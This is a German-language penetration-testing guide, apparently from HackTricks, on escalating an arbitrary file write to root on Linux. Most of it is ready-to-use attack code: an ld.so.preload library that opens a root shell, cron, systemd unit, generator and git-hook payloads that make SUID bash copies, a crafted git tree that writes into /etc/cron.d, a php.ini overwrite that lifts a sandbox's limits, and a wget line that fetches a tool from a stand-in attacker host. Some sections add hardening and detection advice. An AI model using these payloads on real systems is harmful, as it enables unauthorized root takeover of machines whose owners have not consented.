# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Beliebiges Schreiben von Dateien als Root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` ist eine systemweite Liste gemeinsam genutzter Objekte, die der dynamische Linker vor anderen gemeinsam genutzten Objekten lädt. Der Secure-Execution-Modus schränkt das Vorladen zusätzlich ein. Ein Bibliothekspfad wie `/tmp/pe.so` ist daher keine universell anwendbare Technik für SUID-Binärdateien.\
Wenn du die Datei erstellen oder ändern kannst, lädt ein Prozess, der diese Datei lädt, die darin aufgeführte Bibliothek vor seinen anderen gemeinsam genutzten Objekten. Dadurch kann Code im Kontext dieses Prozesses ausgeführt werden.<sup>[[12]](#references)</sup>

Zum Beispiel: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>OCR-Ausgabe als eingeschränktes Schreiben von Dateien

Ein OCR-Dienst, bei dem Aufrufende den Dateinamen für die Speicherung wählen können, kann erkannten Bildtext in eine **eingeschränkte Schreibmöglichkeit für Dateien** verwandeln. Die gespeicherten Bytes bestehen aus dem erkannten Text, nicht aus den Bilddaten. Prüfe daher die OCR-Ausgabe auf Syntaxfehler. Ist das zulässige Zielverzeichnis für die Webausführung freigegeben und erlaubt es einen Dateinamen mit der Endung `.php`, kann dieser Text bei einem Aufruf ausgeführt werden. Bei MakeSense speicherte eine lokal erreichbare OCR-Anwendung den Text unter `/saved/`; der als Root laufende PHP-Server führte die gespeicherte Datei anschließend als Root aus. Das Schreiben war auf dieses Verzeichnis beschränkt; ein Pfad-Traversal wurde nicht nachgewiesen.<sup>[[37]](#references)</sup>

Die bei der Ausführung erlangten Rechte entsprechen denen des **PHP-Serverprozesses**, nicht automatisch denen des OCR-Schreibprozesses. Prüfe, wie das Zielverzeichnis der Ausführung zugeordnet ist, und mit welcher Identität die Laufzeitumgebung ausgeführt wird. Läuft der OCR-Schreibprozess als Root, der Webserver aber ohne erhöhte Rechte, wird PHP dadurch nicht als Root ausgeführt.<sup>[[37]](#references)</sup> Vergleiche das direkte [Muster zum Hochladen ins Web-Root](../../pentesting-web/file-upload/).

### Git-Hooks

**Git-Hooks** sind ausführbare Skripte, die bei Ereignissen in einem Repository ausgeführt werden, darunter Commit- und Merge-Vorgänge. Führt ein **privilegiertes Skript oder ein privilegierter Benutzer** solche Aktionen aus und kann ein Angreifer **in den Ordner `.git` schreiben**, lässt sich der Hook zur **Rechteausweitung** nutzen.<sup>[[13]](#references)</sup>

Zum Beispiel lässt sich **ein Skript generieren** und in einem Git-Repository unter **`.git/hooks`** ablegen, sodass es bei jedem neuen Commit ausgeführt wird:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Pfad-Traversal beim privilegierten Export eines Git-Baums

Ein privilegierter Synchronisierungsdienst kann auf einen Checkout verzichten und stattdessen ein vom Angreifer beeinflusstes Repository mit `git ls-tree` durchgehen, jedes Blob mit `git cat-file` lesen, den gemeldeten Pfad mit einem Staging-Verzeichnis verbinden und die Datei selbst schreiben. Daraus wird ein **beliebiges Schreiben von Dateien mit den Rechten des Synchronisierungsdienstes** , wenn der Dienst `-c safe.directory=*` (wodurch Git die Schutzprüfung für Repositories mit abweichendem Eigentümer deaktiviert) verwendet und das Ziel nicht auf das vorgesehene Verzeichnis beschränkt. Bei einem absoluten Namen eines Tree-Eintrags verwirft Pythons `os.path.join(stage, name)` den Wert von `stage`; ein relativer Name mit `../` verlässt beim Auflösen durch das Dateisystem das vorgesehene Verzeichnis. Da die Anwendung den unveränderten Tree materialisiert, statt Git mit dem Checkout zu beauftragen, schützt die Zurückweisung von Pfadnamen während des Checkouts das Ziel nicht.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Achte in Root-Diensten, Timern, Bereitstellungsagenten, Vorlagenimportern und Sicherungs-/Wiederherstellungsaufträgen auf folgende Code-Struktur:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Ein Tree-Eintrag wird wie folgt codiert: `<mode> SP <name> NUL <raw object ID>` Die Option `git hash-object --literally` lässt absichtlich Objektdaten zu, die bei normaler Verarbeitung oder durch `git fsck` möglicherweise abgelehnt würden. Ein entbehrlicher Klon kann daher einen Baum erstellen, dessen Dateiname ein absoluter Zielpfad ist. Dieses Beispiel erstellt ein Blob für eine Cron-Datei, verpackt den manipulierten Baum in einen Commit und verschiebt einen Branch dorthin; die Ausnutzung erfordert weiterhin die Berechtigung, ein Repository zu aktualisieren, das vom privilegierten Auftrag verwendet wird, sowie einen Git-Server, der das fehlerhafte Objekt akzeptiert.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Die Absicherung muss sowohl die Aufnahme von Repositorys als auch den abschließenden Dateisystemvorgang umfassen:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Ersetzen Sie `safe.directory=*` durch genau die Repositorys, denen der Dienst vertrauen muss, und verarbeiten Sie Repositorys nach Möglichkeit ohne Root-Rechte.
- Weisen Sie absolute Namen sowie alle Komponenten `.` oder `..` vor der Materialisierung zurück. Kanonisieren Sie den Pfad nach dem Zusammenfügen und prüfen Sie, dass das Ziel innerhalb des vorgesehenen Stammverzeichnisses bleibt.
- Vermeiden Sie Symlink-Rennen nach dem Muster „prüfen, dann öffnen“: Öffnen Sie relativ zu einem vertrauenswürdigen Verzeichnisdeskriptor und verwenden Sie unter Linux für vom Angreifer kontrollierte Pfade `openat2()` mit `RESOLVE_BENEATH` sowie `RESOLVE_NO_SYMLINKS`.
- Bevorzugen Sie einen normalen Checkout in einem isolierten Verzeichnis, statt den Checkout anhand der Plumbing-Ausgabe selbst nachzubilden. Falls die Aufnahme von Rohobjekten erforderlich ist, aktivieren Sie die Validierung auf der Empfangsseite, etwa mit `receive.fsckObjects=true`; stufen Sie die pfadbezogenen Meldungen unter `receive.fsck.*`, die zum Zurückweisen manipulierter Bäume erforderlich sind, nicht herab.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Bereitstellung privilegierter Konfiguration

Einige Verwaltungsdienste speichern den vorgesehenen Systemzustand in einer Konfigurationsdatei und stellen ihn später mit erweiterten Rechten bereit. Beispielsweise speichert [openmediavault die Konfiguration in `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), und über seine [RPC-Schnittstelle](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) lassen sich Dienständerungen anwenden. Kann ein Konto mit geringeren Rechten diese Datei schreiben oder ersetzen, prüfen Sie, ob es außerdem eine autorisierte Bereitstellung anfordern kann und ob das ausgewählte Modul das geänderte Feld als Root verarbeitet. SSH-Kontoschlüssel, geplante Befehle und die Paketinstallation haben jeweils unterschiedliche Voraussetzungen; das bloße Vorhandensein einer Datei oder eine beschreibbare XML-Datei belegt keines davon. Prüfen Sie die Berechtigungen der Datei und ihrer übergeordneten Verzeichnisse, die Gruppen des Aufrufers und seine RPC-Autorisierung, die installierte Version sowie den tatsächlichen Verbraucher, ohne die Konfiguration zu bearbeiten oder während der Bestandsaufnahme einen Anwendungsvorgang auszulösen.

Fail2Ban-Aktionsdefinitionen unter `/etc/fail2ban/action.d/` bilden eine weitere Grenze für privilegierte Konfiguration. Ein Benutzer, der dieses Verzeichnis beschreiben und durchsuchen kann, kann möglicherweise eine Aktionsdefinition ersetzen oder eine Überschreibung hinzufügen. Die Verzeichnisberechtigungen allein belegen jedoch keine Codeausführung. Vergewissern Sie sich, dass ein aktiviertes Jail tatsächlich die betroffene Aktion auswählt, der Fail2Ban-Dienst sie mit höheren Rechten ausführt und ein autorisierter Reload/Neustart sowie ein passendes Ban-Ereignis stattfinden werden. Eine nicht damit zusammenhängende sudo-Berechtigung zum Neustart von Fail2Ban ist nur dann relevant, wenn sie für genau den Dienstaufruf gilt und die geänderte Definition geladen wird. Die [Aktionskonfiguration von Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) dokumentiert den Zusammenhang zwischen Aktionsverzeichnis und Jail; ihre [Beispielaktion](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) zeigt, dass `actionban` bei einer Sperrung mit den Rechten des Dienstbenutzers ausgeführt wird. Prüfen Sie Berechtigungen und effektive Konfiguration, ohne Aktionen zu ändern oder während der Bestandsaufnahme Sperren auszulösen.

Eine weitere Grenze entsteht, wenn ein aktiviertes Fail2Ban-Jail eine E-Mail-Aktion mit WHOIS-Anreicherung verwendet. Bei [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) wurde nicht vertrauenswürdiger WHOIS-Text an GNU mailutils `mail` weitergeleitet, dessen Escape-Verarbeitung einen Befehl ausführen konnte. Ein Benutzer mit geringeren Rechten, der Dateien schreiben kann, kann die Antwort möglicherweise beeinflussen, wenn er die Serverüberschreibungskonfiguration des **ausgewählten WHOIS-Clients** ändern kann; [Debians Datei `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) dokumentiert eine solche Datei, doch ihr Pfad und ihre Verwendung variieren je nach Installation. Prüfen Sie das effektive Jail und die Aktion, die Dienstidentität, den tatsächlich verwendeten WHOIS-Client und Konfigurationspfad, die Mailimplementierung, die Antwortsteuerung sowie den installierten Hersteller-Fix oder Backport. Eine beschreibbare WHOIS-Konfigurationsdatei, eine Fail2Ban-Version oder eine Mailaktion allein belegt diese Angriffskette nicht. Vermeiden Sie während der passiven Erfassung Abfragen an externe Server und das Auslösen von Sperren.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP-Dateierstellung und privilegierte Paket-Hooks

Ein erreichbarer TFTP-Dienst kann eine Container- oder lokalen Benutzergrenze überschreiten, wenn seine **effektiven** tftpd-hpa-Einstellungen als Root ausgeführt werden, das Dateisystem-Root als `--secure`-Verzeichnis freigeben und `--create` aktivieren. [Das tftpd-hpa-Handbuch](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) beschreibt die Optionen für Dateierstellung und Benutzer. Damit kommt das Erstellen einer neuen Datei in einem privilegierten Konfigurationsverzeichnis infrage, etwa in `/etc/apt/apt.conf.d/`; eine vorhandene Datei lässt sich möglicherweise dennoch nicht ersetzen. [Das APT-Konfigurationshandbuch](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) dokumentiert `APT::Update::Pre-Invoke`-Befehle. Ein als Root ausgeführtes `apt update` kann nur dann zum Verbraucher mit höheren Rechten werden, **wenn** es die neue Konfigurationsdatei einliest. Prüfen Sie die tatsächlichen Argumente und die Identität des laufenden Daemons, die Netzwerkerreichbarkeit und Filterregeln, die Richtlinie zur Erstellung von Dateien im Zielverzeichnis, den effektiven Geltungsbereich der APT-Konfiguration sowie einen späteren privilegierten Aufruf. Eine Standarddatei, ein beschreibbares Zielverzeichnis oder ein geplanter APT-Befehl allein belegt nicht den gesamten Angriffsweg. Bei einer passiven Erstuntersuchung sollten nur begrenzte lokale Konfigurationen und Metadaten gelesen werden, ohne Dateien hochzuladen oder APT aufzurufen.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron- und Zeitdateien

Wenn Sie **cronbezogene Dateien beschreiben können, die von Root ausgeführt werden**, können Sie in der Regel Code ausführen lassen, sobald der Auftrag das nächste Mal läuft. Interessante Ziele sind unter anderem:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Roots eigene Crontab unter `/var/spool/cron/` oder `/var/spool/cron/crontabs/`
- `systemd`-Timer und die von ihnen gestarteten Dienste

Schnellüberprüfungen:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Typische Angriffspfade:

- **Einen neuen Root-Cronjob anhängen** an `/etc/crontab` oder eine Datei in `/etc/cron.d/`
- **Ein Skript ersetzen** , das bereits von `run-parts` ausgeführt wird
- **Das Ziel eines vorhandenen Timers manipulieren** , indem Sie das gestartete Skript oder Programm ändern

Minimales Beispiel für eine Cron-Nutzlast:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Wenn Sie nur in ein von `run-parts` verwendetes Cron-Verzeichnis schreiben können, legen Sie dort stattdessen eine ausführbare Datei ab:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` ignoriert üblicherweise Dateinamen mit Punkten. Verwenden Sie daher besser Namen wie `backup` statt `backup.sh`.<sup>[[15]](#references)</sup>
- Manche Systeme verwenden `systemd`-Timer anstelle des klassischen Cron. Der Angriffsgedanke ist jedoch derselbe: **Ändern Sie, was Root später ausführen wird**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Service- und Socket-Dateien

Wenn Sie **`systemd`-Unit-Dateien** oder von ihnen referenzierte Dateien schreiben können, können Sie möglicherweise Root-Code ausführen, indem Sie die Unit neu laden und neu starten oder warten, bis der Service-/Socket-Aktivierungspfad ausgelöst wird.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Prüfen Sie auch Schreib- und Suchzugriff auf das System-Unit-Verzeichnis selbst, einschließlich ACLs: Ein Benutzer kann eine neue Unit in `/etc/systemd/system` erstellen, selbst wenn das Lesen/Auflisten des Verzeichnisses verweigert wird. Dieser Pfad allein startet nichts. Stellen Sie sicher, dass der Systemmanager die neue Unit lädt, dass der Aufrufer für ihren Namen eine wirksame, Root-fähige Berechtigung für `systemctl start` oder `restart` (oder einen anderen privilegierten Aktivierungspfad) hat, und dass der Service unter der gewünschten Identität läuft. Bei einer bereits geladenen Unit, die auf der Festplatte geändert wurde, ist möglicherweise `daemon-reload` erforderlich; für eine neu benannte Unit gilt ein anderes Ladeverhalten. Prüfen Sie die genauen sudo-Argumente und Ausschlüsse, bevor Sie eine Wildcard-Regel für Neustarts als ausreichend ansehen. Siehe den [Suchpfad für systemd-Units](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) und die [Ladesemantik und Reload-Semantik von systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Interessante Ziele sind unter anderem:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Drop-in-Overrides in `/etc/systemd/system/<unit>.d/*.conf`
- Service-Skripte/-Binärdateien, auf die durch `ExecStart=`, `ExecStartPre=`, `ExecStartPost=` verwiesen wird
- Beschreibbare `EnvironmentFile=`-Pfade, die von einem Root-Service geladen werden

Schnellüberprüfungen:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Häufige Angriffspfade:

- **`ExecStart=` in einer Root-eigenen Service-Unit überschreiben, die Sie ändern können**
- **Ein Drop-in-Override hinzufügen** mit einem schädlichen `ExecStart=` und zuvor den alten Eintrag löschen
- **Das Skript/die Binärdatei manipulieren** , auf die von der Unit bereits verwiesen wird
- **Einen socket-aktivierten Service kapern** , indem Sie die zugehörige `.service`-Datei ändern, die beim Eingang einer Verbindung am Socket gestartet wird

Beispiel für ein schädliches Override:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Typischer Aktivierungsablauf:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Wenn Sie Services nicht selbst neu starten können, aber eine socket-aktivierte Unit bearbeiten können, müssen Sie möglicherweise nur **auf eine Clientverbindung warten** , um die Ausführung des manipulierten Service als Root auszulösen.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemd-Generatorverzeichnisse

**Systemgeneratoren** sind ausführbare Dateien, die vom Systemmanager gestartet werden, bevor er Unit-Dateien lädt – sowohl beim Systemstart als auch beim Neuladen der Konfiguration. Daher ermöglicht Schreibzugriff auf ein Systemgeneratorverzeichnis (oder auf einen vorhandenen ausführbaren Generator) direkt die Ausführung von Code als Root. Das wird leicht übersehen, wenn bei einer Prüfung nur `*.service`- und `*.timer`-Dateien berücksichtigt werden.<sup>[[35]](#references)[[36]](#references)</sup>

Die übliche Suchreihenfolge ist `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` und `/usr/lib/systemd/system-generators/` (manche Distributionen stellen `/lib/systemd/system-generators/` über die Zusammenführung von `/usr` bereit). Eine ausführbare Datei mit demselben Namen in einem früheren Verzeichnis hat Vorrang vor der späteren. Verwechseln Sie diese **Eingabeverzeichnisse für ausführbare Dateien** nicht mit `/run/systemd/generator`, `/run/systemd/generator.early` und `/run/systemd/generator.late`, die vorübergehende Unit-Ausgaben von Generatoren enthalten.<sup>[[35]](#references)</sup>

Schnellüberprüfungen:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Ein neu erstellter Generator muss das Ausführungsbit gesetzt haben. Wenn der Schreibmechanismus zwar Bytes, aber nicht den Dateimodus steuern kann, nehmen Sie einen bereits ausführbaren Generator als Ziel; beim Überschreiben an Ort und Stelle bleiben seine Metadaten normalerweise erhalten. Ist das Verzeichnis selbst beschreibbar, erstellen Sie einen neuen Eintrag und markieren Sie ihn als ausführbar.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Das Auslösen von `systemctl daemon-reload` für den **System** -Manager erfordert eine entsprechende Berechtigung, führt aber alle Systemgeneratoren erneut aus; andernfalls warten Sie auf einen privilegierten Reload, einen Paketvorgang oder einen Neustart. Benutzergeneratorverzeichnisse wie `~/.config/systemd/user-generators/` werden vom Benutzermanager ausgeführt und verschaffen für sich genommen **keine** Root-Rechte.<sup>[[35]](#references)</sup>

Prüfen Sie zur Härtung und Suche jeden Pfadbestandteil und jede ACL, nicht nur die abschließenden Modusbits. Erfassen Sie Referenz-Hashes und Paketbesitz der Generatoren und richten Sie Alarmmeldungen für Erstellungs-, Umbenennungs-, Inhalts- oder Berechtigungsänderungen in allen Eingabeverzeichnissen für Systemgeneratoren ein. Die Überwachung des Schreibvorgangs ist wichtig, da sich ein einmalig ausgeführter Generator nach der Ausführung selbst löschen kann, während der generierte Unit-Baum unter `/run/systemd/generator*` beim nächsten Reload neu erstellt wird.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Eine restriktive `php.ini` überschreiben, die von einer privilegierten PHP-Sandbox verwendet wird

Manche benutzerdefinierten Daemons überprüfen von Benutzern bereitgestellten PHP-Code, indem sie `php` mit einer **restriktiven `php.ini`** ausführen (zum Beispiel mit `disable_functions=exec,system,...`). Wenn der Sandbox-Code weiterhin über **irgendeinen Schreibmechanismus** verfügt (etwa `file_put_contents`) und Sie den **genauen Pfad zur `php.ini`** erreichen können, können Sie **diese Konfiguration überschreiben** , um die Einschränkungen aufzuheben, und anschließend eine zweite Nutzlast übermitteln, die mit erhöhten Rechten ausgeführt wird.<sup>[[2]](#references)</sup>

Typischer Ablauf:

1. Die erste Nutzlast überschreibt die Sandbox-Konfiguration.
2. Die zweite Nutzlast führt Code aus, nachdem gefährliche Funktionen wieder aktiviert wurden.

Minimales Beispiel (ersetzen Sie den Pfad durch den vom Daemon verwendeten):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Wenn der Daemon als Root läuft (oder die Überprüfung mit Root-eigenen Pfaden durchführt), läuft die zweite Ausführung im Root-Kontext. Dies ist im Wesentlichen eine **Rechteausweitung durch Überschreiben der Konfiguration** , wenn die Sandbox-Laufzeitumgebung weiterhin Dateien schreiben kann.

### binfmt_misc

`binfmt_misc` stellt Registrierungen unter `/proc/sys/fs/binfmt_misc` bereit; jede Registrierung ordnet ein Dateitypmuster einem Interpreter zu. Die Auswirkungen auf Berechtigungen hängen davon ab, wer die Registrierung ändern kann und welcher Prozess später die passende Datei ausführt. Prüfen Sie daher diese Voraussetzungen, bevor Sie dies als Möglichkeit zur Rechteausweitung einstufen.<sup>[[21]](#references)</sup>

Ein ausführbarer Hilfsprozess mit `CAP_DAC_OVERRIDE` kann einen separaten Registrierungsweg darstellen, wenn er von Aufrufenden kontrollierte Daten entgegennimmt und nach `/proc/sys/fs/binfmt_misc/register` schreibt – selbst wenn die Aufrufenden diesen Eintrag nicht direkt beschreiben können. Prüfen Sie die Eingabe- und Schreibvorgänge des Hilfsprozesses, ohne ihn während der Bestandsaufnahme auszuführen. Wenn eine registrierte Regel das Flag `C` verwendet, erhält der Interpreter Anmeldedaten, die auf der passenden Binärdatei basieren; eine passende SUID-Datei im Besitz von Root kann daher einen vom Aufrufenden kontrollierten Interpreter als Root ausführen. Prüfen Sie den `binfmt_misc`-Mount und die Registrierungsrichtlinie, die effektive Fähigkeit des Hilfsprozesses, die genaue Regel und den Interpreterpfad, das ausführbare SUID-Ziel sowie, ob `no_new_privs` oder ein `nosuid`-Mount den SUID-Wechsel unterdrückt. Ein Capability-Bit oder ein eingebetteter Pfad-String allein ist lediglich ein Ansatzpunkt für die Prüfung.<sup>[[21]](#references)</sup> Siehe [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) zu den Bedingungen, unter denen SUID unterdrückt wird.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Schema-Handler überschreiben (z. B. http: oder https:)

Desktop-Umgebungen verwenden MIME-Zuordnungen und Desktop-Einträge, um eine Anwendung für URI-Schemata auszuwählen. Ein Angreifer, der in die entsprechenden benutzerspezifischen Konfigurations- und Desktop-Eintragsverzeichnisse schreiben kann, kann diese Schemata auf einen von ihm kontrollierten Starter umleiten. Durch Ändern der Datei `$HOME/.config/mimeapps.list`, sodass HTTP- und HTTPS-URL-Handler auf eine schädliche Datei verweisen (zum Beispiel `x-scheme-handler/http=evil.desktop` und `x-scheme-handler/https=evil.desktop`), kann ein Benutzerklick diesen Desktop-Eintrag aufrufen.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root führt benutzerschreibbare Skripte/Programme aus

Wenn ein privilegierter Ablauf etwas wie `/bin/sh /home/username/.../script` ausführt (oder eine beliebige Binärdatei in einem Verzeichnis, das einem unprivilegierten Benutzer gehört), kannst du es kapern:<sup>[[1]](#references)</sup>

- **Ausführung erkennen:** Überwache mit pspy Prozesse, um zu erfassen, wann Root benutzergesteuerte Pfade aufruft.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Schreibbarkeit bestätigen:** Stelle sicher, dass sowohl die Zieldatei als auch ihr Verzeichnis deinem Benutzer gehören oder für ihn beschreibbar sind.
- **Ziel kapern:** Sichere die ursprüngliche Binärdatei bzw. das Skript und lege eine Payload ab, die eine SUID-Shell erstellt (oder eine andere Root-Aktion ausführt); stelle dann die Berechtigungen wieder her:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Privilegierte Aktion auslösen** (z. B. durch Drücken einer UI-Schaltfläche, die den Helferprozess startet). Wenn Root den gekaperten Pfad erneut ausführt, hole dir mit `./rootshell -p` die Shell mit erhöhten Rechten.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Dateiänderung privilegierter Binärdateien nur im Seiten-Cache

Manche Kernel-Fehler verändern die Datei nicht **auf dem Datenträger**. Stattdessen erlauben sie dir, nur die **Kopie im Seiten-Cache** einer lesbaren Datei zu verändern. Wenn du eine **setuid** - oder anderweitig von **Root ausgeführte** Binärdatei angreifen kannst, führt die nächste Ausführung möglicherweise vom Angreifer kontrollierte Bytes aus dem Arbeitsspeicher aus und erhöht so die Berechtigungen, obwohl der Datei-Hash auf dem Datenträger unverändert bleibt.<sup>[[3]](#references)[[4]](#references)</sup>

Das lässt sich als **nur zur Laufzeit wirksame Dateischreibprimitive** verstehen:<sup>[[3]](#references)</sup>

- **Datenträger bleibt unverändert**: Der Inode und die Bytes auf dem Datenträger ändern sich nicht
- **Speicher ist verändert**: Prozesse, die die zwischengespeicherte Seite lesen oder ausführen, erhalten den vom Angreifer veränderten Inhalt
- **Wirkung ist vorübergehend**: Die Änderung verschwindet nach einem Neustart oder wenn der Cache verdrängt wird

Diese Primitive liegt zwischen dem klassischen **beliebigen Dateischreiben** und älteren **Angriffen auf den Seiten-Cache** wie Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW beruhte auf einem Race-Condition-Angriff
- Bei Dirty Pipe gab es Einschränkungen hinsichtlich der Schreibposition
- Eine Primitive, die nur den Seiten-Cache betrifft, kann zuverlässiger sein, wenn der verwundbare Pfad direkte Schreibzugriffe in zwischengespeicherte, dateigestützte Seiten ermöglicht

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Allgemeiner Privilegienausweitungsablauf

1. Beschaffe eine Kernel-Primitive, mit der sich in **dateigestützte Seiten des Seiten-Caches** schreiben lässt
2. Verwenden Sie es gegen eine **lesbare privilegierte Binärdatei** oder eine andere Datei, die als Root ausgeführt wird
3. Die Ausführung **vor** dem Entfernen der Seite aus dem Cache auslösen
4. Codeausführung als Root erreichen, während die Datei auf dem Datenträger weiterhin unverändert aussieht

Typische Ziele mit hohem Wert:

- **setuid-Root** -Binärdateien
- Hilfsprogramme, die von **Root-Diensten** gestartet werden
- Binärdateien, die häufig aus **Containern mit gemeinsam genutztem Host-Kernel/Seiten-Cache** ausgeführt werden

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Beispielpfad mit AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) ist ein gutes Beispiel für diese Klasse. Der anfällige Pfad lag in der Linux-Userspace-API für Kryptografie (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` kann Referenzen auf Seiten-Cache-Seiten aus einer lesbaren Datei in die TX-Scatterlist der Kryptografie verschieben
- Der In-place-Entschlüsselungspfad von `algif_aead` verwendete Quell- und Zielpuffer wieder
- `authencesn` schrieb dann in den Ziel-Tag-Bereich
- Wenn dieser Bereich weiterhin auf gesplicte, dateigestützte Seiten verwies, landete der Schreibvorgang im **Seiten-Cache der Zieldatei**

Die interessante Technik ist also nicht die CVE selbst, sondern das Muster:

- **dateigestützte Cache-Seiten in ein Kernel-Subsystem einspeisen**
- das Subsystem dazu bringen, sie als **beschreibbare Ausgabe zu behandeln**
- eine kleine, kontrollierte Überschreibung im Speicher auslösen

Der öffentliche PoC verwendete wiederholte **4-Byte-Schreibvorgänge** , um `/usr/bin/su` im Speicher zu patchen, und führte die Datei dann aus.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Beispielpfad für ESP / XFRM + Netfilter-TEE-Klon

